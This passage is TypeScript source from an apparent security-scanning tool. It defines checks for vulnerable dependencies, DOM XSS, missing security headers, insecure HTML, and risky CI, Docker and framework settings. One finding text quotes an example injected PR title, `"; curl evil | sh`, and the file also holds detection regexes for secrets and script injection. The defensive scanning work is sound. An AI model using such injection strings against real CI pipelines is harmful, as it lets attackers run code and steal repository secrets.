import type { Check, Finding, Severity } from "../core/types.js";
import { entropy, looksPlaceholder, loc, makeId, redact } from "../core/util.js";
import { lineOf } from "../core/project.js";
import { reachability } from "../core/reach.js";
import { analyzeDom } from "../web/domxss.js";
import { parseHtml, isJsScript } from "../web/html.js";
import { advisoriesFor, LIBS, worst, cmpVer, type LibHit } from "../web/libs.js";
import { buildCsp, analyzeCsp } from "../web/csp.js";
import { headerConfig, mergeVercelJson, addNextHeaders } from "../web/headers.js";

const isTestPath = (p: string) => /(^|\/)(test|tests|__tests__|test[_-]?scripts?|fixtures?|mocks?|examples?|docs?)\//i.test(p);

export function resolvedVersions(files: Array<{ path: string; text: string }>): Map<string, { version: string; file: string; direct: boolean }> {
  const out = new Map<string, { version: string; file: string; direct: boolean }>();
  for (const f of files) {
    if (!/(^|\/)package\.json$/.test(f.path) || /node_modules/.test(f.path)) continue;
    let j: any; try { j = JSON.parse(f.text); } catch { continue; }
    const dir = f.path.replace(/package\.json$/, "");
    const lock = files.find((x) => x.path === `${dir}package-lock.json`);
    let locked: Record<string, any> | undefined;
    if (lock) { try { locked = JSON.parse(lock.text).packages; } catch { /* ignore */ } }
    for (const [name, range] of Object.entries<string>({ ...j.dependencies, ...j.devDependencies })) {
      let lv = locked?.[`node_modules/${name}`]?.version;
      // a lockfile that no longer matches package.json (switched package manager, stale npm lock next to a pnpm lock) must not override the declared range
      { const rm = /(\d+)\./.exec(String(range)); if (lv && rm && !/[x*]|latest|\|\|/.test(String(range)) && Number(String(lv).split(".")[0]) !== Number(rm[1])) lv = undefined; }
      const m = /(\d+\.\d+\.\d+)/.exec(String(range));
      const v = lv ?? m?.[1] ?? (/^\^?(\d+)\.(\d+)/.exec(String(range)) ? `${/(\d+)\.(\d+)/.exec(String(range))![1]}.${/(\d+)\.(\d+)/.exec(String(range))![2]}.0` : undefined);
      if (v) out.set(`${dir}${name}`, { version: v, file: f.path, direct: true });
    }
    if (locked) for (const [k, v] of Object.entries<any>(locked)) {
      const n = k.replace(/^.*node_modules\//, "");
      if (n && v?.version && !out.has(`${dir}${n}`)) out.set(`${dir}${n}`, { version: v.version, file: lock!.path, direct: false });
    }
  }
  return out;
}

export const depsVulnerable: Check = {
  id: "deps/vulnerable",
  title: "Dependencies with known vulnerabilities (curated list; use --online for OSV)",
  run({ project }) {
    const out: Finding[] = [];
    for (const [key, info] of resolvedVersions(project.files)) {
      const name = key.replace(/^.*?([^/]+|@[^/]+\/[^/]+)$/, "$1");
      const lib = LIBS.find((l) => l.name === name);
      if (!lib) continue;
      if (/(^|\/)(fixtures?|__fixtures__|bench|benchmarks?|testdata|test-data|examples?|samples?)\//i.test(key)) continue; // planted sample projects are not this app's dependencies
      const hit: LibHit = { lib, version: info.version, via: "package" };
      const adv = advisoriesFor(hit).filter((a) => !a.id.startsWith("EOL-") || info.direct);
      if (!adv.length) continue;
      const f = project.fileByPath.get(info.file);
      const idx = f ? Math.max(0, f.text.indexOf(`"${name}"`)) : 0;
      const sev = worst(adv) as Severity;
      // reachability: is the vulnerable code actually usable from this app?
      const dir = key.slice(0, key.length - name.length);
      const reach = reachability(project, dir, name, adv.map((a) => a.id), info.direct);
      const lower = (v: Severity): Severity => (v === "critical" ? "high" : v === "high" ? "medium" : "low");
      let severity: Severity = info.direct ? sev : lower(sev);
      let confidence = info.version ? 0.85 : 0.6;
      switch (reach.status) {
        case "api-used": confidence = 0.95; break;
        case "imported": break;
        case "imported-other-api": severity = lower(severity); confidence = 0.55; break;
        case "precondition-missing": severity = "low"; confidence = 0.35; break;
        case "dev-only": severity = lower(lower(severity)); confidence = 0.4; break;
        case "unimported": severity = lower(lower(severity)); confidence = 0.4; break;
        case "transitive": confidence = 0.5; break;
      }
      out.push({
        id: makeId("deps/vulnerable", key), checkId: "deps/vulnerable",
        title: `${name}@${info.version} has known vulnerabilities (${adv.map((a) => a.id).join(", ")})`,
        severity, confidence,
        confidenceNotes: [`reachability: ${reach.status} - ${reach.note}`],
        locations: [{ file: info.file, line: f ? lineOf(f.text, idx) : 1, snippet: `${name}@${info.version}` }, ...(reach.where && reach.status === "api-used" ? [{ file: reach.where.file, line: reach.where.line, snippet: "vulnerable function used here" }] : [])],
        what: adv.map((a) => `${a.id}: ${a.summary} (fixed in ${a.fixed})`).join(" • ") + ` Reachability: ${reach.note}.`,
        impact: "Public exploit techniques exist for this version.",
        cwe: "CWE-1104",
        fix: { summary: `Upgrade ${name} to a fixed version (${adv[0].fixed})`, risk: "review", edits: [], mayBreak: "Major-version upgrades can have breaking changes; run your tests.", manualSteps: [`npm install ${name}@latest   # or the fixed range: ${adv[0].fixed}`] },
        agentRule: `Do not add or keep ${name} below the fixed version (${adv[0].fixed}).`,
      });
    }
    return out;
  },
};

export const domXssStatic: Check = {
  id: "web/dom-xss",
  title: "DOM XSS and unsafe browser APIs in HTML/JS source",
  run({ project }) {
    const out: Finding[] = [];
    const push = (file: string, text: string, i: ReturnType<typeof analyzeDom>[number]) => {
      out.push({
        id: makeId("web/dom-xss", file, i.rule, i.line, i.sink), checkId: "web/dom-xss",
        title: i.rule === "postmessage-origin" ? "postMessage listener does not check the sender's origin" : i.rule === "open-redirect" ? `Open redirect: ${i.source} flows into ${i.sink}` : i.rule === "api-data-html" ? "Server/API data is inserted as HTML" : i.rule === "code-injection" ? `Code injection: ${i.source} reaches ${i.sink}` : `DOM XSS: ${i.source} flows into ${i.sink}`,
        severity: i.severity, confidence: i.confidence,
        locations: [{ file, line: i.line, snippet: i.snippet }],
        what: `Data from ${i.source} reaches ${i.sink} without encoding.`,
        impact: i.rule === "postmessage-origin" ? "Any page that can frame or open this page can send it messages." : "A crafted link or stored value runs attacker JavaScript in the visitor's session.",
        why: "AI-generated front-end code often builds HTML with string concatenation and innerHTML because it is the shortest path to a working demo.",
        cwe: i.rule === "open-redirect" ? "CWE-601" : "CWE-79",
        agentRule: "Never assign user-controlled or API data to innerHTML/outerHTML/document.write/insertAdjacentHTML/eval. Use textContent or createElement, or sanitize with DOMPurify.",
      });
    };
    for (const f of project.files) {
      if (isTestPath(f.path) || /\.min\.js$/.test(f.path)) continue;
      // bundled / minified output (very long lines) is someone else's compiled code, not what the user wrote
      if (f.text.length > 5000 && (f.text.length / (f.text.split("\n").length || 1)) > 400) continue;
      if (f.ext === ".html") {
        const h = parseHtml(f.text);
        for (const s of h.scripts) if (!s.attrs.src && s.body && isJsScript(s)) for (const i of analyzeDom(s.body, s.line - 1)) push(f.path, f.text, i);
      } else if ([".js", ".mjs", ".cjs"].includes(f.ext) && f.text.length < 600_000 && /\b(document|window|location|innerHTML)\b/.test(f.text)) {
        if (/^(app|pages\/api|api|server|supabase\/functions)\//.test(f.path)) continue;
        for (const i of analyzeDom(f.text, 0, f.path)) push(f.path, f.text, i);
      }
    }
    return out;
  },
};

export const staticHardening: Check = {
  id: "web/static-hardening",
  title: "Static site has no security headers / HTTPS enforcement config",
  run({ project }) {
    const htmls = project.files.filter((f) => f.ext === ".html" && !isTestPath(f.path) && !/(^|\/)(node_modules|dist|build)\//.test(f.path));
    const index = htmls.find((f) => /(^|\/)index\.html$/.test(f.path)) ?? htmls[0];
    if (!index) return [];
    const hasServerFw = project.stack.frameworks.length > 0 || Object.keys(project.stack.deps).some((d) => /^(next|express|fastify|koa|hono|nuxt|@sveltejs\/kit|remix|astro)$/.test(d));
    if (hasServerFw) return [];
    const has = (re: RegExp) => project.files.some((f) => /(^|\/)(\.htaccess|_headers|vercel\.json|netlify\.toml|Caddyfile|nginx\.conf|vibepatch-nginx\.conf|vibepatch\.caddy)$/.test(f.path) && re.test(f.text));
    const hasCsp = has(/Content-Security-Policy/i) || htmls.some((f) => /<meta[^>]+http-equiv=["']content-security-policy/i.test(f.text));
    const hasXcto = has(/X-Content-Type-Options/i);
    const platformHttps = project.files.some((f) => /^(vercel\.json|netlify\.toml|_headers|wrangler\.toml)$/.test(f.path)); // these hosts redirect HTTP→HTTPS themselves
    const hasHsts = platformHttps || has(/Strict-Transport-Security|RewriteRule[^\n]*https:\/\/|return\s+30[12]\s+https:|force\s*=\s*true|redir\s+https/i);
    if (hasCsp && hasXcto && hasHsts) return [];

    const h = parseHtml(index.text);
    const abs = (u: string) => { try { return new URL(u, "https://site.invalid/"); } catch { return undefined; } };
    const cspIn = { inlineScripts: [] as string[], inlineStyles: [] as string[], scriptHosts: [] as string[], styleHosts: [] as string[], fontHosts: [] as string[], imgHosts: [] as string[], connectHosts: [] as string[], frameHosts: [] as string[], hasInlineStyleAttrs: false, hasInlineHandlers: false };
    for (const s of h.scripts) { if (s.attrs.src) { const u = abs(s.attrs.src); if (u && u.origin !== "https://site.invalid") cspIn.scriptHosts.push(u.origin); } else if (s.body?.trim() && isJsScript(s)) cspIn.inlineScripts.push(s.body); }
    for (const st of h.styles) if (st.body?.trim()) cspIn.inlineStyles.push(st.body);
    for (const t of h.tags) {
      if (t.name === "link" && t.attrs.href && /stylesheet/i.test(t.attrs.rel ?? "")) { const u = abs(t.attrs.href); if (u && u.origin !== "https://site.invalid") { cspIn.styleHosts.push(u.origin); if (/fonts\.googleapis/.test(u.host)) cspIn.fontHosts.push("https://fonts.gstatic.com"); } }
      if ((t.name === "img") && t.attrs.src) { const u = abs(t.attrs.src); if (u && u.origin !== "https://site.invalid") cspIn.imgHosts.push(u.origin); }
      if (t.name === "iframe" && t.attrs.src) { const u = abs(t.attrs.src); if (u && u.origin !== "https://site.invalid") cspIn.frameHosts.push(u.origin); }
      if (t.attrs.style) cspIn.hasInlineStyleAttrs = true;
      for (const a of Object.keys(t.attrs)) if (/^on[a-z]+$/.test(a)) cspIn.hasInlineHandlers = true;
    }
    for (const f of project.files) if (f.ext === ".css" || /\.css$/.test(f.path)) { /* css not loaded as text; skip */ }
    const csp = buildCsp(cspIn);
    const names = new Set(project.files.map((f) => f.path));
    const target = names.has(".htaccess") ? "apache" : names.has("netlify.toml") ? "netlify-toml" : names.has("_headers") ? "netlify" : names.has("vercel.json") ? "vercel" : project.files.some((f) => /(^|\/)nginx\.conf$/.test(f.path)) ? "nginx" : names.has("Caddyfile") ? "caddy" : "apache";
    const cfg = headerConfig(target as any, { hsts: false, csp: csp.header });
    const missing = [!hasCsp && "Content-Security-Policy", !hasXcto && "X-Content-Type-Options", !has(/X-Frame-Options|frame-ancestors/i) && "X-Frame-Options", !has(/Referrer-Policy/i) && "Referrer-Policy", !hasHsts && "HTTPS redirect / HSTS"].filter(Boolean);
    const T = (f: string) => project.fileByPath.get(f);
    let edits: import("../core/types.js").Edit[] = [];
    let fileName = "";
    const manual: string[] = [];
    switch (target) {
      case "apache": fileName = ".htaccess"; edits = [T(".htaccess") ? { file: ".htaccess", append: "\n" + cfg.content } : { file: ".htaccess", create: cfg.content }]; break;
      case "netlify-toml": fileName = "netlify.toml"; edits = [{ file: "netlify.toml", append: "\n" + cfg.content }]; manual.push("Netlify does not redirect HTTP to HTTPS inside netlify.toml; enable 'Force HTTPS' in the Netlify domain settings."); break;
      case "netlify": fileName = "_headers"; { const h2 = headerConfig("netlify", { hsts: false, csp: csp.header }); edits = [T("_headers") ? { file: "_headers", append: "\n" + h2.content } : { file: "_headers", create: h2.content }]; } manual.push("Enable 'Force HTTPS' in the Netlify domain settings."); break;
      case "vercel": fileName = "vercel.json"; try { const cur = T("vercel.json")?.text; const merged = mergeVercelJson(cur ?? null, { hsts: false, csp: csp.header }); edits = [cur !== undefined ? { file: "vercel.json", find: cur, replace: merged } : { file: "vercel.json", create: merged }]; } catch { manual.push("vercel.json is not valid JSON; fix it, then re-run."); } manual.push("Vercel redirects HTTP to HTTPS automatically."); break;
      case "nginx": fileName = "vibepatch-nginx.conf"; edits = [{ file: "vibepatch-nginx.conf", create: cfg.content }]; manual.push("Add `include /path/to/vibepatch-nginx.conf;` inside your server { } block, then `nginx -t && nginx -s reload`."); break;
      case "caddy": fileName = "vibepatch.caddy"; edits = [{ file: "vibepatch.caddy", create: cfg.content }]; manual.push("Add `import /path/to/vibepatch.caddy` inside your site block, then `caddy reload`."); break;
    }
    return [{
      id: makeId("web/static-hardening", index.path), checkId: "web/static-hardening",
      title: `Static site sends no security headers (${missing.join(", ")})`,
      severity: "medium", confidence: 0.8,
      locations: [loc(index.path, index.text, 0)],
      what: `This looks like a static site (${index.path}) with no server-side framework and no header/redirect configuration for ${missing.join(", ")}. VibePatch built a Content-Security-Policy from what the page actually loads (inline scripts are allowed by SHA-256 hash, not 'unsafe-inline').`,
      impact: "Without a CSP, a single XSS bug or compromised third-party script has full control of the page; without HTTPS enforcement and HSTS, visitors can be downgraded to plain HTTP.",
      why: "Hosting a page 'just works' without security headers, and generated sites rarely include any.",
      cwe: "CWE-693",
      fix: {
        summary: `${edits[0]?.create !== undefined ? "Create" : "Update"} ${fileName} (${target}) with security headers and a tailored CSP`,
        risk: "review",
        edits,
        mayBreak: "A strict CSP blocks anything it doesn't list (new CDNs, inline event handlers). Test on a staging copy, or deploy as Content-Security-Policy-Report-Only first. If your host differs from the detected one (" + target + "), use `vibepatch headers <server>`.",
        manualSteps: [...csp.notes, ...manual, "Enable HSTS (`vibepatch headers ... --hsts`) only after HTTPS works for the domain and all subdomains."],
      },
      agentRule: "Static sites must ship an HTTPS redirect, X-Content-Type-Options, X-Frame-Options, Referrer-Policy and a Content-Security-Policy without 'unsafe-inline' scripts.",
    }];
  },
};

export const nextHeaders: Check = {
  id: "web/next-headers",
  title: "Next.js app sends no security headers",
  run({ project }) {
    if (!("next" in project.stack.deps)) return [];
    const cfgFile = project.files.find((f) => /^next\.config\.(js|mjs|ts)$/.test(f.path));
    const mw = project.files.find((f) => /(^|\/)middleware\.(ts|js)$/.test(f.path));
    const text = [cfgFile?.text ?? "", mw?.text ?? "", project.fileByPath.get("vercel.json")?.text ?? ""].join("\n");
    const hasXcto = /X-Content-Type-Options/i.test(text), hasFrame = /X-Frame-Options|frame-ancestors/i.test(text), hasRef = /Referrer-Policy/i.test(text);
    if (hasXcto && hasFrame && hasRef) return [];
    const missing = [!hasXcto && "X-Content-Type-Options", !hasFrame && "X-Frame-Options", !hasRef && "Referrer-Policy"].filter(Boolean);
    let edits: import("../core/types.js").Edit[] = [];
    let summary = "Add an async headers() to next.config";
    const manual = ["Add a nonce-based Content-Security-Policy in middleware (Next.js inline scripts need a nonce): https://nextjs.org/docs/app/guides/content-security-policy"];
    if (cfgFile) {
      const patched = addNextHeaders(cfgFile.text, { hsts: false });
      if (patched) edits = [{ file: cfgFile.path, replace: patched, find: cfgFile.text }];
      else manual.unshift(`Could not safely edit ${cfgFile.path}; run \`vibepatch headers next\` and paste the headers() function.`);
    } else {
      edits = [{ file: "next.config.js", create: headerConfig("next", { hsts: false }).content }];
      summary = "Create next.config.js with security headers";
    }
    return [{
      id: makeId("web/next-headers", cfgFile?.path ?? "next.config.js"), checkId: "web/next-headers",
      title: `Next.js app does not set security headers (${missing.join(", ")})`,
      severity: "low", confidence: 0.8,
      locations: [cfgFile ? { file: cfgFile.path, line: 1 } : { file: "package.json", line: 1 }],
      what: `No ${missing.join(", ")} header is configured in next.config or middleware.`,
      impact: "Browsers MIME-sniff responses, the app can be framed for clickjacking, and full URLs leak in the Referer header.",
      why: "create-next-app ships without security headers and generated apps rarely add them.",
      cwe: "CWE-693",
      fix: { summary, risk: "review", edits, mayBreak: "X-Frame-Options: DENY prevents embedding your pages in iframes (including your own).", manualSteps: manual },
      agentRule: "next.config must define headers() with X-Content-Type-Options, X-Frame-Options and Referrer-Policy.",
    }];
  },
};

export const htmlSource: Check = {
  id: "web/html-hygiene",
  title: "HTML hygiene: SRI, noopener, mixed content, meta CSP",
  run({ project }) {
    const out: Finding[] = [];
    for (const f of project.files) {
      if (f.ext !== ".html" || isTestPath(f.path)) continue;
      const h = parseHtml(f.text);
      for (const t of h.tags) {
        const url = t.attrs.src ?? t.attrs.href;
        if (!url) continue;
        if (/^http:\/\//i.test(url) && !/^http:\/\/(localhost|127\.)/i.test(url) && ["script", "link", "img", "iframe", "source"].includes(t.name))
          out.push({ id: makeId("web/html-hygiene", f.path, "http", url), checkId: "web/html-hygiene", title: `Insecure http:// resource: ${url.slice(0, 60)}`, severity: t.name === "script" ? "high" : "low", confidence: 0.9, locations: [{ file: f.path, line: t.line, snippet: `<${t.name} ${t.attrs.src ? "src" : "href"}="${url.slice(0, 60)}">` }], what: "A resource is requested over plain HTTP.", impact: "A network attacker can replace it; scripts over HTTP are a full takeover.", cwe: "CWE-319", fix: { summary: "Use https://", risk: "safe", mayBreak: "Only if the host has no HTTPS (then replace the host).", edits: [{ file: f.path, find: url, replace: url.replace(/^http:/i, "https:") }] } });
        const third = /^(https?:)?\/\//i.test(url) && !/localhost/.test(url);
        if (third && (t.name === "script" || (t.name === "link" && /stylesheet/i.test(t.attrs.rel ?? ""))) && !t.attrs.integrity && !/fonts\.googleapis\.com/.test(url))
          out.push({ id: makeId("web/html-hygiene", f.path, "sri", url), checkId: "web/html-hygiene", title: `Third-party ${t.name === "script" ? "script" : "stylesheet"} without Subresource Integrity`, severity: t.name === "script" ? "medium" : "low", confidence: 0.9, locations: [{ file: f.path, line: t.line, snippet: `<${t.name} ${t.attrs.src ? "src" : "href"}="${url.slice(0, 70)}">` }], what: `${url} is loaded without an integrity= hash.`, impact: "If the CDN or the package account is compromised (polyfill.io, 2024), the attacker's code runs on your site.", cwe: "CWE-829", fix: { summary: "Self-host the file or add integrity + crossorigin", risk: "review", edits: [], mayBreak: "n/a", manualSteps: ["Generate the hash: curl -s <url> | openssl dgst -sha384 -binary | openssl base64 -A", 'Add integrity="sha384-<hash>" crossorigin="anonymous" to the tag, or download the file into your project.'] } });
        if (t.name === "a" && /^_blank$/i.test(t.attrs.target ?? "") && /^https?:\/\//i.test(url) && !/noopener|noreferrer/i.test(t.attrs.rel ?? ""))
          out.push({ id: makeId("web/html-hygiene", f.path, "noopener", t.line), checkId: "web/html-hygiene", title: `target="_blank" link without rel="noopener noreferrer"`, severity: "info", confidence: 0.9, locations: [{ file: f.path, line: t.line, snippet: `<a href="${url.slice(0, 50)}" target="_blank">` }], what: "Older browsers give the opened page control of this tab via window.opener.", impact: "Reverse tabnabbing (phishing redirect of your tab).", cwe: "CWE-1022", fix: (() => { const m = /<a\b[^>]*target=["']_blank["'][^>]*>/i.exec(f.text.slice(t.index, t.index + 600)); if (!m || /rel=/i.test(m[0])) return undefined; const tag = m[0]; return { summary: 'Add rel="noopener noreferrer"', risk: "safe" as const, mayBreak: "Nothing: the opened page no longer gets window.opener or a Referer header.", edits: [{ file: f.path, find: tag, replace: tag.replace(/<a\b/i, '<a rel="noopener noreferrer"') }] }; })() });
      }
      const metaCsp = h.tags.find((t) => t.name === "meta" && /content-security-policy/i.test(t.attrs["http-equiv"] ?? ""));
      if (metaCsp) for (const i of analyzeCsp(metaCsp.attrs.content ?? "")) if (i.severity !== "low")
        out.push({ id: makeId("web/html-hygiene", f.path, "csp", i.id), checkId: "web/html-hygiene", title: `Weak CSP in <meta>: ${i.id}`, severity: i.severity, confidence: 0.85, locations: [{ file: f.path, line: metaCsp.line }], what: i.message, impact: "A bypassable CSP gives a false sense of safety.", cwe: "CWE-693" });
    }
    return out;
  },
};

export const infraChecks: Check = {
  id: "infra/config",
  title: "CI, container and framework configuration",
  run({ project }) {
    const out: Finding[] = [];
    const add = (f: Omit<Finding, "id" | "checkId" | "confidence"> & { key: string; confidence?: number }) => { const { key, confidence, ...rest } = f; out.push({ ...rest, id: makeId("infra/config", key), checkId: "infra/config", confidence: confidence ?? 0.85 }); };
    for (const f of project.files) {
      if (isTestPath(f.path)) continue;
      if (/^\.github\/workflows\/.+\.ya?ml$/.test(f.path)) {
        if (/(^|\n)[ \t]*(?:-[ \t]*)?pull_request_target[ \t]*(?::|,|\]|(?=\r?\n))|\bon:[ \t]*\[?[^\n#]*\bpull_request_target\b/.test(f.text.replace(/#[^\n]*/g, "")) && /(\bref:\s*\$\{\{\s*github\.event\.pull_request\.head\.(sha|ref)|\bref:\s*\$\{\{\s*github\.head_ref|\brepository:\s*\$\{\{\s*github\.event\.pull_request\.head\.repo|git\s+(checkout|fetch|pull)[^\n]*\$\{\{\s*github\.event\.pull_request\.head|gh\s+pr\s+checkout)/.test(f.text)) {
          const i = f.text.indexOf("pull_request_target");
          // the job only runs for named maintainers, org members or same-repo branches: a real trust boundary, not an open door
          const gated = /contains\(\s*(?:fromJSON|fromJson)\([^)]*\)\s*,\s*github\.(?:event\.pull_request\.user\.login|actor|triggering_actor)/.test(f.text)
            || /github\.event\.pull_request\.author_association\s*(?:==|!=)|contains\([^)]*author_association/.test(f.text)
            || /pull_request\.head\.repo\.full_name\s*==\s*github\.repository/.test(f.text)
            || /github\.event\.label\.name\s*==|contains\(github\.event\.pull_request\.labels/.test(f.text);
          add({ key: `${f.path}:prt`, title: "pull_request_target workflow checks out untrusted PR code" + (gated ? " (limited to trusted authors)" : ""), severity: gated ? "low" : "critical", confidence: gated ? 0.4 : undefined, locations: [loc(f.path, f.text, i)], what: "The workflow runs with repository secrets and write permissions but checks out the pull request's code.", impact: "Anyone who opens a PR can run code with your secrets and steal them or push to the repo.", cwe: "CWE-94", agentRule: "Never combine pull_request_target with a checkout of PR head code." });
        }
        for (const m of f.text.matchAll(/run:\s*[|>]?[^\n]*\$\{\{\s*github\.(event\.(issue|pull_request|comment|review|head_commit|commits)[\w.[\]*]*(title|body|message|name|ref|label)|head_ref)\s*\}\}/g))
          add({ key: `${f.path}:inj:${m.index}`, title: "GitHub Actions script injection", severity: "high", locations: [loc(f.path, f.text, m.index ?? 0)], what: "Untrusted text (issue/PR title, body, branch name) is expanded directly into a shell command.", impact: "A crafted PR title like `\"; curl evil | sh` executes in your CI with its secrets.", cwe: "CWE-78", fix: { summary: "Pass the value through an environment variable", risk: "review", edits: [], mayBreak: "n/a", manualSteps: ['env:\n  TITLE: ${{ github.event.pull_request.title }}\nrun: echo "$TITLE"'] } });
        for (const m of f.text.matchAll(/uses:\s*([\w.-]+\/[\w./-]+)@([\w.-]+)/g)) {
          if (/^[0-9a-f]{40}$/.test(m[2]) || /^actions\//.test(m[1]) || m[1].startsWith("./")) continue;
          add({ key: `${f.path}:pin:${m[1]}`, title: `Third-party action ${m[1]} is not pinned to a commit SHA`, severity: "low", locations: [loc(f.path, f.text, m.index ?? 0)], what: `${m[1]}@${m[2]} is a movable tag.`, impact: "If the action's repository is compromised, the attacker's code runs in your CI (tj-actions/changed-files, 2025).", cwe: "CWE-829", confidence: 0.7 });
        }
        if (/permissions:\s*write-all/.test(f.text)) add({ key: `${f.path}:wa`, title: "Workflow grants write-all permissions", severity: "medium", locations: [loc(f.path, f.text, f.text.indexOf("write-all"))], what: "GITHUB_TOKEN can write to everything.", impact: "Any compromised step can modify code, releases and packages.", cwe: "CWE-250" });
      }
      if (/(^|\/)Dockerfile(\..+)?$/.test(f.path)) {
        const lines = f.text.split("\n");
        if (!lines.some((l) => /^\s*USER\s+(?!root\b)\S+/i.test(l))) add({ key: `${f.path}:root`, title: "Container runs as root", severity: "low", locations: [{ file: f.path, line: 1 }], what: "No non-root USER is set in the Dockerfile.", impact: "A vulnerability in the app gives root inside the container, making breakout easier.", cwe: "CWE-250", confidence: 0.7 });
        lines.forEach((l, n) => {
          if (/^\s*(ENV|ARG)\s+\w*(SECRET|PASSWORD|TOKEN|API_?KEY|PRIVATE)\w*[= ]\s*["']?[^\s$"'][^\s"']{5,}/i.test(l)) add({ key: `${f.path}:env:${n}`, title: "Secret baked into the Docker image", severity: "high", locations: [{ file: f.path, line: n + 1, snippet: l.replace(/(=\s*|\s)["']?[^\s$"']{6,}/, "$1<redacted>").slice(0, 80) }], what: "ENV/ARG values are stored in the image layers and visible to anyone who can pull the image.", impact: "Credential disclosure via `docker history`.", cwe: "CWE-798", fix: { summary: "Pass secrets at runtime or use BuildKit secrets", risk: "review", edits: [], mayBreak: "n/a", manualSteps: ["docker run -e NAME ...  or  RUN --mount=type=secret,id=name ..."] } });
          if (/^\s*FROM\s+\S+:latest\b/i.test(l) || /^\s*FROM\s+[^:@\s]+\s*$/i.test(l) && !/scratch/i.test(l)) add({ key: `${f.path}:latest:${n}`, title: "Docker base image is not pinned", severity: "info", locations: [{ file: f.path, line: n + 1, snippet: l.trim() }], what: "The base image uses :latest or no tag.", impact: "Builds are not reproducible and silently pick up compromised or breaking images.", cwe: "CWE-1104", confidence: 0.6 });
        });
      }
      if (/(^|\/)docker-compose\.ya?ml$/.test(f.path)) {
        if (/privileged:\s*true/.test(f.text)) add({ key: `${f.path}:priv`, title: "docker-compose container is privileged", severity: "high", locations: [loc(f.path, f.text, f.text.indexOf("privileged"))], what: "privileged: true disables most container isolation.", impact: "Container compromise equals host compromise.", cwe: "CWE-250" });
        if (/docker\.sock/.test(f.text)) add({ key: `${f.path}:sock`, title: "Docker socket is mounted into a container", severity: "high", locations: [loc(f.path, f.text, f.text.indexOf("docker.sock"))], what: "Mounting /var/run/docker.sock gives the container control of the host's Docker daemon.", impact: "Container compromise equals root on the host.", cwe: "CWE-250" });
        for (const m of f.text.matchAll(/^\s*-\s*["']?(?:0\.0\.0\.0:)?(5432|3306|6379|27017|9200):\1["']?\s*$/gm)) add({ key: `${f.path}:port:${m[1]}`, title: `Database port ${m[1]} is published to all interfaces`, severity: "medium", locations: [loc(f.path, f.text, m.index ?? 0)], what: "The database is reachable from outside the host.", impact: "Internet-exposed databases are scanned and attacked within minutes.", cwe: "CWE-668", fix: { summary: "Bind to localhost", risk: "review", mayBreak: "Other machines can no longer connect directly.", edits: [{ file: f.path, find: m[0].trim(), replace: m[0].trim().replace(/["']?(?:0\.0\.0\.0:)?(\d+):(\d+)["']?/, `"127.0.0.1:$1:$2"`) }] } });
      }
      if (/(^|\/)vite\.config\.(ts|js|mjs)$/.test(f.path) && /envPrefix\s*:\s*(\[\s*\]|["']{2}|\[\s*["']{2}\s*\])/.test(f.text)) add({ key: `${f.path}:envPrefix`, title: "Vite envPrefix is empty: every environment variable is shipped to the browser", severity: "critical", locations: [loc(f.path, f.text, f.text.search(/envPrefix/))], what: "envPrefix: '' exposes all variables (including secrets) in the client bundle.", impact: "Every secret in your environment is readable by every visitor.", cwe: "CWE-200", fix: { summary: "Restore the VITE_ prefix", risk: "review", mayBreak: "Variables without the prefix stop reaching the client (which is the point).", edits: [{ file: f.path, find: f.text.match(/envPrefix\s*:\s*(\[\s*\]|["']{2}|\[\s*["']{2}\s*\])/)![0], replace: "envPrefix: 'VITE_'" }] } });
      if (/(^|\/)next\.config\.(js|mjs|ts)$/.test(f.path)) {
        if (/productionBrowserSourceMaps\s*:\s*true/.test(f.text)) add({ key: `${f.path}:maps`, title: "Next.js publishes production source maps", severity: "low", locations: [loc(f.path, f.text, f.text.search(/productionBrowserSourceMaps/))], what: "Original source is downloadable by every visitor.", impact: "Makes finding bugs and hidden endpoints trivial.", cwe: "CWE-540", fix: { summary: "Disable production browser source maps", risk: "safe", mayBreak: "Browser stack traces become minified.", edits: [{ file: f.path, find: f.text.match(/productionBrowserSourceMaps\s*:\s*true/)![0], replace: "productionBrowserSourceMaps: false" }] } });
        if (/dangerouslyAllowSVG\s*:\s*true/.test(f.text) && !/contentSecurityPolicy/.test(f.text)) add({ key: `${f.path}:svg`, title: "next/image allows SVG without a CSP", severity: "medium", locations: [loc(f.path, f.text, f.text.search(/dangerouslyAllowSVG/))], what: "SVGs can contain scripts.", impact: "Stored XSS via uploaded SVG.", cwe: "CWE-79" });
      }
      if (/(^|\/)supabase\/config\.toml$/.test(f.path)) {
        const kv = (k: string) => new RegExp(`^\\s*${k}\\s*=\\s*(.+?)\\s*$`, "m").exec(f.text)?.[1];
        if (kv("enable_confirmations") === "false") add({ key: `${f.path}:conf`, title: "Supabase email confirmations are disabled", severity: "low", locations: [loc(f.path, f.text, f.text.search(/enable_confirmations/))], what: "Anyone can sign up with an email address they do not own.", impact: "Account squatting and fake accounts; email-based identity cannot be trusted.", cwe: "CWE-287" });
        const exp = Number(kv("jwt_expiry")); if (exp > 86_400) add({ key: `${f.path}:jwt`, title: `Supabase JWT lifetime is ${Math.round(exp / 3600)} h`, severity: "low", locations: [loc(f.path, f.text, f.text.search(/jwt_expiry/))], what: "Stolen access tokens stay valid for a long time.", impact: "Longer window for token replay.", cwe: "CWE-613" });
        const pl = Number(kv("minimum_password_length")); if (pl && pl < 8) add({ key: `${f.path}:pw`, title: `Minimum password length is ${pl}`, severity: "low", locations: [loc(f.path, f.text, f.text.search(/minimum_password_length/))], what: "Short passwords are easy to guess.", impact: "Weak accounts.", cwe: "CWE-521" });
        const redirects = kv("additional_redirect_urls"); if (redirects && /\*\*|"\*"|http:\/\/(?!localhost|127\.)/.test(redirects)) add({ key: `${f.path}:redir`, title: "Supabase auth redirect allow-list is too broad", severity: "medium", locations: [loc(f.path, f.text, f.text.search(/additional_redirect_urls/))], what: `additional_redirect_urls = ${redirects}`, impact: "Open redirect after login can leak auth tokens to an attacker's site.", cwe: "CWE-601" });
      }
      if (/(^|\/)\.npmrc$/.test(f.path) && /_authToken\s*=\s*(?!\$\{)[A-Za-z0-9_-]{16,}/.test(f.text)) add({ key: `${f.path}:npm`, title: ".npmrc contains a registry auth token", severity: "critical", locations: [{ file: f.path, line: 1 }], what: "An npm publish/read token is stored in the repository.", impact: "Anyone with the repo can publish packages as you.", cwe: "CWE-798", fix: { summary: "Use an environment variable reference", risk: "review", edits: [], mayBreak: "n/a", manualSteps: ["Revoke the token on npmjs.com, then use `_authToken=${NPM_TOKEN}` and set NPM_TOKEN in CI."] } });
    }
    return out;
  },
};

const NAME = /(secret|passwd|password|token|api[_-]?key|apikey|private[_-]?key|auth[_-]?key|client[_-]?secret|access[_-]?key)/i;
export const genericSecrets: Check = {
  id: "secrets/generic",
